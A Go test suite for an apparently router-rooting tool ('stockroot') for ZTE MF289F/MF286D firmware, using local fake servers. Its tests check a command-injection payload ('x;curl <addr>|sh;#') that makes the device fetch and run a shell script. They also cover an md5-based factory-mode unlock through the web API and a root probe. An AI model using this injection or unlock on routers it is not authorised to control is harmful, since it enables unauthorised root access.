package stockroot

import (
	"bytes"
	"context"
	"crypto/md5"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"regexp"
	"strings"
	"sync"
	"testing"
	"time"
)

type fakeChkSvr struct {
	ln        net.Listener
	port      int
	handler   func(script string) ([]byte, int, error)
	realShell bool
	errCh     chan error
	wg        sync.WaitGroup
}

func startFakeChkSvr(t *testing.T, firmware string, handler func(script string) ([]byte, int, error), realShell ...bool) *fakeChkSvr {
	t.Helper()
	ln, err := net.Listen("tcp4", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	f := &fakeChkSvr{
		ln:        ln,
		port:      ln.Addr().(*net.TCPAddr).Port,
		handler:   handler,
		realShell: len(realShell) > 0 && realShell[0],
		errCh:     make(chan error, 8),
	}
	f.wg.Add(1)
	go func() {
		defer f.wg.Done()
		for {
			conn, err := ln.Accept()
			if err != nil {
				return
			}
			f.wg.Add(1)
			go func() {
				defer f.wg.Done()
				defer conn.Close()
				if err := f.serveConn(conn, firmware); err != nil {
					f.errCh <- err
				}
			}()
		}
	}()
	t.Cleanup(func() {
		_ = ln.Close()
		f.wg.Wait()
		select {
		case err := <-f.errCh:
			t.Errorf("fake chkSvr: %v", err)
		default:
		}
	})
	return f
}

func (f *fakeChkSvr) serveConn(conn net.Conn, firmware string) error {
	_ = conn.SetDeadline(time.Now().Add(5 * time.Second))
	frame := make([]byte, chkRequestSize)
	if _, err := io.ReadFull(conn, frame); err != nil {
		return err
	}
	response := make([]byte, chkResponseSize)
	switch frame[0] {
	case 0xe6:
		response[0] = 0xe6
		copy(response[0x01:0x81], frame[1:])
		copy(response[0x81:0x101], firmware)
		_, err := conn.Write(response)
		return err
	case 0xd1:
		response[0] = 0xd1
		payload := string(cString(frame[1:]))
		if !strings.HasPrefix(payload, "x;curl ") || !strings.HasSuffix(payload, "|sh;#") {
			response[1] = 0xff
			_, _ = conn.Write(response)
			return fmt.Errorf("unexpected injection payload %q", payload)
		}
		addr := strings.TrimSuffix(strings.TrimPrefix(payload, "x;curl "), "|sh;#")
		client := &http.Client{Timeout: 3 * time.Second}
		resp, err := client.Get("http://" + addr + "/")
		if err != nil {
			response[1] = 0xff
			_, _ = conn.Write(response)
			return err
		}
		scriptBytes, readErr := io.ReadAll(resp.Body)
		_ = resp.Body.Close()
		if readErr != nil || resp.StatusCode != http.StatusOK {
			response[1] = 0xff
			_, _ = conn.Write(response)
			return fmt.Errorf("script fetch failed: status=%d err=%v", resp.StatusCode, readErr)
		}
		if f.realShell {
			cmd := exec.Command("/bin/sh", "-c", string(scriptBytes))
			output, err := cmd.CombinedOutput()
			if err != nil {
				response[1] = 0xff
				_, _ = conn.Write(response)
				return fmt.Errorf("real callback script failed: %w: %s", err, output)
			}
			_, err = conn.Write(response)
			return err
		}
		output, rc, err := f.handler(string(scriptBytes))
		if err != nil {
			response[1] = 0xff
			_, _ = conn.Write(response)
			return err
		}
		tokenMatch := regexp.MustCompile(`X-MF289F-Token: ([0-9a-f]{32})`).FindSubmatch(scriptBytes)
		if tokenMatch == nil {
			response[1] = 0xff
			_, _ = conn.Write(response)
			return fmt.Errorf("result token missing from script")
		}
		token := string(tokenMatch[1])
		body := append(append([]byte(nil), output...), []byte("\n"+token+fmt.Sprintf("%d", rc)+"\n")...)
		req, err := http.NewRequest(http.MethodPut, "http://"+addr+"/result", bytes.NewReader(body))
		if err != nil {
			return err
		}
		req.Header.Set("X-MF289F-Token", token)
		resultResp, err := client.Do(req)
		if err != nil {
			response[1] = 0xff
			_, _ = conn.Write(response)
			return err
		}
		_ = resultResp.Body.Close()
		if resultResp.StatusCode != http.StatusOK {
			response[1] = 0xff
			_, _ = conn.Write(response)
			return fmt.Errorf("result upload returned %s", resultResp.Status)
		}
		_, err = conn.Write(response)
		return err
	default:
		return fmt.Errorf("unexpected opcode 0x%02x", frame[0])
	}
}

func testClient(port int) *Client {
	return NewClient(Config{
		RouterIP:       "127.0.0.1",
		LocalIP:        "127.0.0.1",
		ChkSvrPort:     port,
		CommandTimeout: 5 * time.Second,
	})
}

func TestRunUsesVerifiedInjectionAndBinaryResult(t *testing.T) {
	wantOutput := []byte("hello\n")
	fake := startFakeChkSvr(t, SupportedFirmware, func(script string) ([]byte, int, error) {
		if !strings.Contains(script, "sh -c 'printf hello; exit 7'") {
			return nil, 0, fmt.Errorf("command missing from script: %s", script)
		}
		return wantOutput, 7, nil
	})
	res, err := testClient(fake.port).Run(context.Background(), "printf hello; exit 7")
	if err != nil {
		t.Fatal(err)
	}
	if res.ExitCode != 7 || res.Stdout != string(wantOutput) || res.Bytes != int64(len(wantOutput)) {
		t.Fatalf("unexpected result: %+v", res)
	}
	m := md5.Sum(wantOutput)
	s := sha256.Sum256(wantOutput)
	if res.MD5 != hex.EncodeToString(m[:]) || res.SHA256 != hex.EncodeToString(s[:]) {
		t.Fatalf("hash mismatch: %+v", res)
	}
}

func TestRunWithRealShellAndChunkedCurl(t *testing.T) {
	if _, err := exec.LookPath("curl"); err != nil {
		t.Skip("curl is not installed")
	}
	if _, err := os.Stat("/bin/sh"); err != nil {
		t.Skip("POSIX shell is not installed")
	}
	fake := startFakeChkSvr(t, SupportedFirmware, nil, true)
	res, err := testClient(fake.port).Run(context.Background(), "printf 'hello\\nreal\\n'; exit 7")
	if err != nil {
		t.Fatal(err)
	}
	if res.ExitCode != 7 || res.Stdout != "hello\nreal\n" {
		t.Fatalf("unexpected real shell result: %+v", res)
	}
}

func TestStreamExcludesStderrWhileRunAndStreamCombinedIncludeIt(t *testing.T) {
	if _, err := exec.LookPath("curl"); err != nil {
		t.Skip("curl is not installed")
	}
	if _, err := os.Stat("/bin/sh"); err != nil {
		t.Skip("POSIX shell is not installed")
	}
	fake := startFakeChkSvr(t, SupportedFirmware, nil, true)
	client := testClient(fake.port)
	cmd := "printf 'BIN_PAYLOAD'; printf 'ECC failed: 0\\n' >&2"

	var streamOut bytes.Buffer
	res, err := client.Stream(context.Background(), cmd, &streamOut)
	if err != nil {
		t.Fatal(err)
	}
	if res.ExitCode != 0 || streamOut.String() != "BIN_PAYLOAD" {
		t.Fatalf("Stream mixed stderr into binary output: got=%q res=%+v", streamOut.String(), res)
	}

	runRes, err := client.Run(context.Background(), cmd)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(runRes.Stdout, "BIN_PAYLOAD") || !strings.Contains(runRes.Stdout, "ECC failed: 0") {
		t.Fatalf("Run should retain combined stdout+stderr, got %q", runRes.Stdout)
	}

	var combinedOut bytes.Buffer
	combRes, err := client.StreamCombined(context.Background(), cmd, &combinedOut)
	if err != nil {
		t.Fatal(err)
	}
	if combRes.ExitCode != 0 || !strings.Contains(combinedOut.String(), "BIN_PAYLOAD") || !strings.Contains(combinedOut.String(), "ECC failed: 0") {
		t.Fatalf("StreamCombined should retain combined stdout+stderr, got %q", combinedOut.String())
	}
}

func TestStreamPreservesLargeBinaryOutput(t *testing.T) {
	wantOutput := make([]byte, 512*1024+37)
	for i := range wantOutput {
		wantOutput[i] = byte(i * 31)
	}
	fake := startFakeChkSvr(t, SupportedFirmware, func(script string) ([]byte, int, error) {
		return wantOutput, 0, nil
	})
	var got bytes.Buffer
	res, err := testClient(fake.port).Stream(context.Background(), "cat /dev/mtdblock6", &got)
	if err != nil {
		t.Fatal(err)
	}
	if !bytes.Equal(got.Bytes(), wantOutput) || res.Bytes != int64(len(wantOutput)) || res.ExitCode != 0 {
		t.Fatalf("binary stream mismatch: got=%d result=%+v", got.Len(), res)
	}
}

func TestProbeChecksExactFirmwareAndRoot(t *testing.T) {
	fake := startFakeChkSvr(t, SupportedFirmware, func(script string) ([]byte, int, error) {
		if !strings.Contains(script, "sh -c 'id'") {
			return nil, 0, fmt.Errorf("identity command missing")
		}
		return []byte("uid=0(admin) gid=0(admin)\n"), 0, nil
	})
	rep, err := testClient(fake.port).Probe(context.Background())
	if err != nil {
		t.Fatal(err)
	}
	if !rep.Root || rep.Firmware != SupportedFirmware || !rep.VerifiedFirmware || rep.Transport != "chksvr-root" {
		t.Fatalf("unexpected probe report: %+v", rep)
	}
}

func TestProbeAllowsUntestedFirmwareWithFlag(t *testing.T) {
	const otherFW = "CR_OTHER_DEVICE_V1.0.0B01"
	fake := startFakeChkSvr(t, otherFW, func(script string) ([]byte, int, error) {
		return []byte("uid=0(admin) gid=0(admin)\n"), 0, nil
	})
	rep, err := testClient(fake.port).Probe(context.Background())
	if err != nil {
		t.Fatal(err)
	}
	if !rep.Root || rep.Firmware != otherFW || rep.VerifiedFirmware {
		t.Fatalf("expected untested firmware probe report, got %+v", rep)
	}
}

func TestProbeRecognizesNordicMF286DB14(t *testing.T) {
	fake := startFakeChkSvr(t, SupportedMF286DFirmware, func(script string) ([]byte, int, error) {
		return []byte("uid=0(root) gid=0(root)\n"), 0, nil
	})
	rep, err := testClient(fake.port).Probe(context.Background())
	if err != nil {
		t.Fatal(err)
	}
	if !rep.VerifiedFirmware || rep.DeviceID != "mf286d" || rep.Firmware != SupportedMF286DFirmware {
		t.Fatalf("unexpected MF286D probe: %+v", rep)
	}
}

func TestProbeAcceptsVodafoneITB10(t *testing.T) {
	const itB10 = "CR_VDFITMF289F1V1.0.0B10"
	fake := startFakeChkSvr(t, itB10, func(script string) ([]byte, int, error) {
		return []byte("uid=0(admin) gid=0(admin)\n"), 0, nil
	})
	rep, err := testClient(fake.port).Probe(context.Background())
	if err != nil {
		t.Fatal(err)
	}
	if !rep.Root || rep.Firmware != itB10 || rep.VerifiedFirmware {
		t.Fatalf("unexpected IT B10 probe report: %+v", rep)
	}
}

func TestUploadBytesServesExactDataAndChecksStatus(t *testing.T) {
	want := []byte{0, 1, 2, 3, 0xff, 0x00, 0x42}
	fake := startFakeChkSvr(t, SupportedFirmware, func(script string) ([]byte, int, error) {
		match := regexp.MustCompile(`(https?://[0-9.]+:[0-9]+/[0-9a-f]+/upload\.bin)`).FindStringSubmatch(script)
		if match == nil {
			return nil, 0, fmt.Errorf("upload URL missing: %s", script)
		}
		resp, err := http.Get(match[1])
		if err != nil {
			return nil, 0, err
		}
		defer resp.Body.Close()
		got, err := io.ReadAll(resp.Body)
		if err != nil || !bytes.Equal(got, want) {
			return nil, 0, fmt.Errorf("uploaded data mismatch: %v %x", err, got)
		}
		return nil, 0, nil
	})
	n, md5Hex, shaHex, err := testClient(fake.port).UploadBytes(context.Background(), want, "/tmp/test.bin")
	if err != nil {
		t.Fatal(err)
	}
	m := md5.Sum(want)
	s := sha256.Sum256(want)
	if n != int64(len(want)) || md5Hex != hex.EncodeToString(m[:]) || shaHex != hex.EncodeToString(s[:]) {
		t.Fatalf("unexpected upload metadata: n=%d md5=%s sha=%s", n, md5Hex, shaHex)
	}
}

func startFakeChkSvrOnPort(t *testing.T, port int, firmware string, handler func(script string) ([]byte, int, error)) *fakeChkSvr {
	t.Helper()
	ln, err := net.Listen("tcp4", fmt.Sprintf("127.0.0.1:%d", port))
	if err != nil {
		t.Fatal(err)
	}
	f := &fakeChkSvr{
		ln:      ln,
		port:    port,
		handler: handler,
		errCh:   make(chan error, 8),
	}
	f.wg.Add(1)
	go func() {
		defer f.wg.Done()
		for {
			conn, err := ln.Accept()
			if err != nil {
				return
			}
			f.wg.Add(1)
			go func() {
				defer f.wg.Done()
				defer conn.Close()
				if err := f.serveConn(conn, firmware); err != nil {
					f.errCh <- err
				}
			}()
		}
	}()
	t.Cleanup(func() {
		_ = ln.Close()
		f.wg.Wait()
		select {
		case err := <-f.errCh:
			t.Errorf("fake chkSvr: %v", err)
		default:
		}
	})
	return f
}

func reserveFreePort(t *testing.T) int {
	t.Helper()
	ln, err := net.Listen("tcp4", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	port := ln.Addr().(*net.TCPAddr).Port
	_ = ln.Close()
	return port
}

func TestProbeAutoEnablesFactoryModeViaHTTPAPI(t *testing.T) {
	chkPort := reserveFreePort(t)
	waInner := "BD_VDFDEMF289FV1.0.0B08"
	rd := "1234567890abcdef"
	wantAD := md5Hex(md5Hex(waInner+SupportedFirmware) + rd)

	var mu sync.Mutex
	var changeModeCalls int
	var httpPort int

	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		wantReferer := fmt.Sprintf("http://127.0.0.1:%d/index.html", httpPort)
		if got := r.Header.Get("Referer"); got != wantReferer {
			http.Error(w, "bad referer: "+got, http.StatusForbidden)
			return
		}
		switch {
		case r.Method == http.MethodGet && r.URL.Path == "/goform/goform_get_cmd_process":
			switch r.URL.Query().Get("cmd") {
			case "wa_inner_version":
				_ = json.NewEncoder(w).Encode(map[string]string{"wa_inner_version": waInner})
			case "cr_version":
				_ = json.NewEncoder(w).Encode(map[string]string{"cr_version": SupportedFirmware})
			case "RD":
				_ = json.NewEncoder(w).Encode(map[string]string{"RD": rd})
			default:
				http.Error(w, "unknown cmd", http.StatusBadRequest)
			}
		case r.Method == http.MethodPost && r.URL.Path == "/goform/goform_set_cmd_process":
			if err := r.ParseForm(); err != nil {
				http.Error(w, err.Error(), http.StatusBadRequest)
				return
			}
			if r.FormValue("goformId") != "CHANGE_MODE" || r.FormValue("change_mode") != "1" || r.FormValue("AD") != wantAD {
				_ = json.NewEncoder(w).Encode(map[string]string{"result": "failure"})
				return
			}
			mu.Lock()
			changeModeCalls++
			mu.Unlock()
			startFakeChkSvrOnPort(t, chkPort, SupportedFirmware, func(script string) ([]byte, int, error) {
				return []byte("uid=0(admin) gid=0(admin)\n"), 0, nil
			})
			_ = json.NewEncoder(w).Encode(map[string]string{"result": "success"})
		default:
			http.NotFound(w, r)
		}
	}))
	defer srv.Close()
	httpPort = srv.Listener.Addr().(*net.TCPAddr).Port

	client := NewClient(Config{
		RouterIP:       "127.0.0.1",
		LocalIP:        "127.0.0.1",
		ChkSvrPort:     chkPort,
		HTTPPort:       httpPort,
		CommandTimeout: 5 * time.Second,
	})
	rep, err := client.Probe(context.Background())
	if err != nil {
		t.Fatal(err)
	}
	if !rep.Root || rep.Firmware != SupportedFirmware || !rep.VerifiedFirmware {
		t.Fatalf("unexpected probe report: %+v", rep)
	}
	mu.Lock()
	defer mu.Unlock()
	if changeModeCalls != 1 {
		t.Fatalf("expected 1 CHANGE_MODE call, got %d", changeModeCalls)
	}
}

func TestAutoEnableAllowsOtherFirmwareViaHTTPAPI(t *testing.T) {
	chkPort := reserveFreePort(t)
	waInner := "BD_VDFITMF289F1V1.0.0B01"
	crVer := "CR_VDFITMF289F1V1.0.0B01"
	rd := "abcdef0123456789"
	wantAD := md5Hex(md5Hex(waInner+crVer) + rd)

	var postSeen bool
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch {
		case r.Method == http.MethodGet && r.URL.Path == "/goform/goform_get_cmd_process":
			switch r.URL.Query().Get("cmd") {
			case "wa_inner_version":
				_ = json.NewEncoder(w).Encode(map[string]string{"wa_inner_version": waInner})
			case "cr_version":
				_ = json.NewEncoder(w).Encode(map[string]string{"cr_version": crVer})
			case "RD":
				_ = json.NewEncoder(w).Encode(map[string]string{"RD": rd})
			default:
				http.Error(w, "unexpected cmd", http.StatusBadRequest)
			}
		case r.Method == http.MethodPost && r.URL.Path == "/goform/goform_set_cmd_process":
			if err := r.ParseForm(); err != nil {
				http.Error(w, err.Error(), http.StatusBadRequest)
				return
			}
			if r.FormValue("goformId") != "CHANGE_MODE" || r.FormValue("change_mode") != "1" || r.FormValue("AD") != wantAD {
				_ = json.NewEncoder(w).Encode(map[string]string{"result": "failure"})
				return
			}
			postSeen = true
			startFakeChkSvrOnPort(t, chkPort, crVer, func(script string) ([]byte, int, error) {
				return []byte("uid=0(admin) gid=0(admin)\n"), 0, nil
			})
			_ = json.NewEncoder(w).Encode(map[string]string{"result": "success"})
		default:
			http.NotFound(w, r)
		}
	}))
	defer srv.Close()

	client := NewClient(Config{
		RouterIP:       "127.0.0.1",
		LocalIP:        "127.0.0.1",
		ChkSvrPort:     chkPort,
		HTTPPort:       srv.Listener.Addr().(*net.TCPAddr).Port,
		CommandTimeout: 5 * time.Second,
	})
	rep, err := client.Probe(context.Background())
	if err != nil {
		t.Fatal(err)
	}
	if !postSeen {
		t.Fatalf("expected CHANGE_MODE POST on untested firmware")
	}
	if !rep.Root || rep.Firmware != crVer || rep.VerifiedFirmware {
		t.Fatalf("unexpected probe report: %+v", rep)
	}
}

func TestProbeClassifiesFactoryModeChkSvrAndCallbackFailures(t *testing.T) {
	waInner := "BD_VDFDEMF289FV1.0.0B11"
	crVer := "CR_VDFDEMF289FV1.0.0B11"
	rd := "abcdef0123456789"

	t.Run("factory mode rejected", func(t *testing.T) {
		chkPort := reserveFreePort(t)
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			if r.Method == http.MethodGet {
				switch r.URL.Query().Get("cmd") {
				case "wa_inner_version":
					_ = json.NewEncoder(w).Encode(map[string]string{"wa_inner_version": waInner})
				case "cr_version":
					_ = json.NewEncoder(w).Encode(map[string]string{"cr_version": crVer})
				case "RD":
					_ = json.NewEncoder(w).Encode(map[string]string{"RD": rd})
				}
				return
			}
			_ = json.NewEncoder(w).Encode(map[string]string{"result": "failure"})
		}))
		defer srv.Close()

		c := NewClient(Config{RouterIP: "127.0.0.1", LocalIP: "127.0.0.1", ChkSvrPort: chkPort, HTTPPort: srv.Listener.Addr().(*net.TCPAddr).Port})
		_, err := c.Probe(context.Background())
		if !errors.Is(err, ErrFactoryMode) {
			t.Fatalf("got %v, want ErrFactoryMode", err)
		}
		var netErr net.Error
		if errors.As(err, &netErr) {
			t.Fatalf("factory mode error should not wrap net.Error: %v", err)
		}
	})

	t.Run("chkSvr does not open after factory mode", func(t *testing.T) {
		prev := factoryModeWait
		factoryModeWait = 60 * time.Millisecond
		defer func() { factoryModeWait = prev }()

		chkPort := reserveFreePort(t)
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			if r.Method == http.MethodGet {
				switch r.URL.Query().Get("cmd") {
				case "wa_inner_version":
					_ = json.NewEncoder(w).Encode(map[string]string{"wa_inner_version": waInner})
				case "cr_version":
					_ = json.NewEncoder(w).Encode(map[string]string{"cr_version": crVer})
				case "RD":
					_ = json.NewEncoder(w).Encode(map[string]string{"RD": rd})
				}
				return
			}
			_ = json.NewEncoder(w).Encode(map[string]string{"result": "success"})
		}))
		defer srv.Close()

		c := NewClient(Config{RouterIP: "127.0.0.1", LocalIP: "127.0.0.1", ChkSvrPort: chkPort, HTTPPort: srv.Listener.Addr().(*net.TCPAddr).Port})
		_, err := c.Probe(context.Background())
		if !errors.Is(err, ErrChkSvrClosed) {
			t.Fatalf("got %v, want ErrChkSvrClosed", err)
		}
	})

	t.Run("no callback before timeout", func(t *testing.T) {
		ln, err := net.Listen("tcp4", "127.0.0.1:0")
		if err != nil {
			t.Fatal(err)
		}
		defer ln.Close()
		go func() {
			for {
				conn, err := ln.Accept()
				if err != nil {
					return
				}
				go func(c net.Conn) {
					defer c.Close()
					frame := make([]byte, chkRequestSize)
					if _, err := io.ReadFull(c, frame); err != nil {
						return
					}
					resp := make([]byte, chkResponseSize)
					resp[0] = frame[0]
					if frame[0] == 0xe6 {
						copy(resp[0x01:0x81], frame[1:])
						copy(resp[0x81:0x101], crVer)
					}
					// For 0xd1, return status 0 without invoking the callback.
					_, _ = c.Write(resp)
				}(conn)
			}
		}()

		ctx, cancel := context.WithTimeout(context.Background(), 120*time.Millisecond)
		defer cancel()
		c := NewClient(Config{RouterIP: "127.0.0.1", LocalIP: "127.0.0.1", ChkSvrPort: ln.Addr().(*net.TCPAddr).Port})
		_, err = c.Probe(ctx)
		if !errors.Is(err, ErrNoCallback) || !errors.Is(err, context.DeadlineExceeded) {
			t.Fatalf("got %v, want ErrNoCallback + DeadlineExceeded", err)
		}
	})

	t.Run("0xd1 rejected", func(t *testing.T) {
		ln, err := net.Listen("tcp4", "127.0.0.1:0")
		if err != nil {
			t.Fatal(err)
		}
		defer ln.Close()
		go func() {
			for {
				conn, err := ln.Accept()
				if err != nil {
					return
				}
				go func(c net.Conn) {
					defer c.Close()
					frame := make([]byte, chkRequestSize)
					if _, err := io.ReadFull(c, frame); err != nil {
						return
					}
					resp := make([]byte, chkResponseSize)
					resp[0] = frame[0]
					if frame[0] == 0xe6 {
						copy(resp[0x01:0x81], frame[1:])
						copy(resp[0x81:0x101], crVer)
					} else if frame[0] == 0xd1 {
						resp[1] = 1
					}
					_, _ = c.Write(resp)
				}(conn)
			}
		}()

		c := NewClient(Config{RouterIP: "127.0.0.1", LocalIP: "127.0.0.1", ChkSvrPort: ln.Addr().(*net.TCPAddr).Port})
		_, err = c.Probe(context.Background())
		if !errors.Is(err, ErrAccessDenied) {
			t.Fatalf("got %v, want ErrAccessDenied", err)
		}
	})

	t.Run("router completely unreachable stays network error", func(t *testing.T) {
		chkPort := reserveFreePort(t)
		httpPort := reserveFreePort(t)
		c := NewClient(Config{RouterIP: "127.0.0.1", LocalIP: "127.0.0.1", ChkSvrPort: chkPort, HTTPPort: httpPort})
		_, err := c.Probe(context.Background())
		if err == nil || errors.Is(err, ErrFactoryMode) || errors.Is(err, ErrChkSvrClosed) || errors.Is(err, ErrNoCallback) || errors.Is(err, ErrAccessDenied) {
			t.Fatalf("unexpected sentinel for unreachable router: %v", err)
		}
	})
}
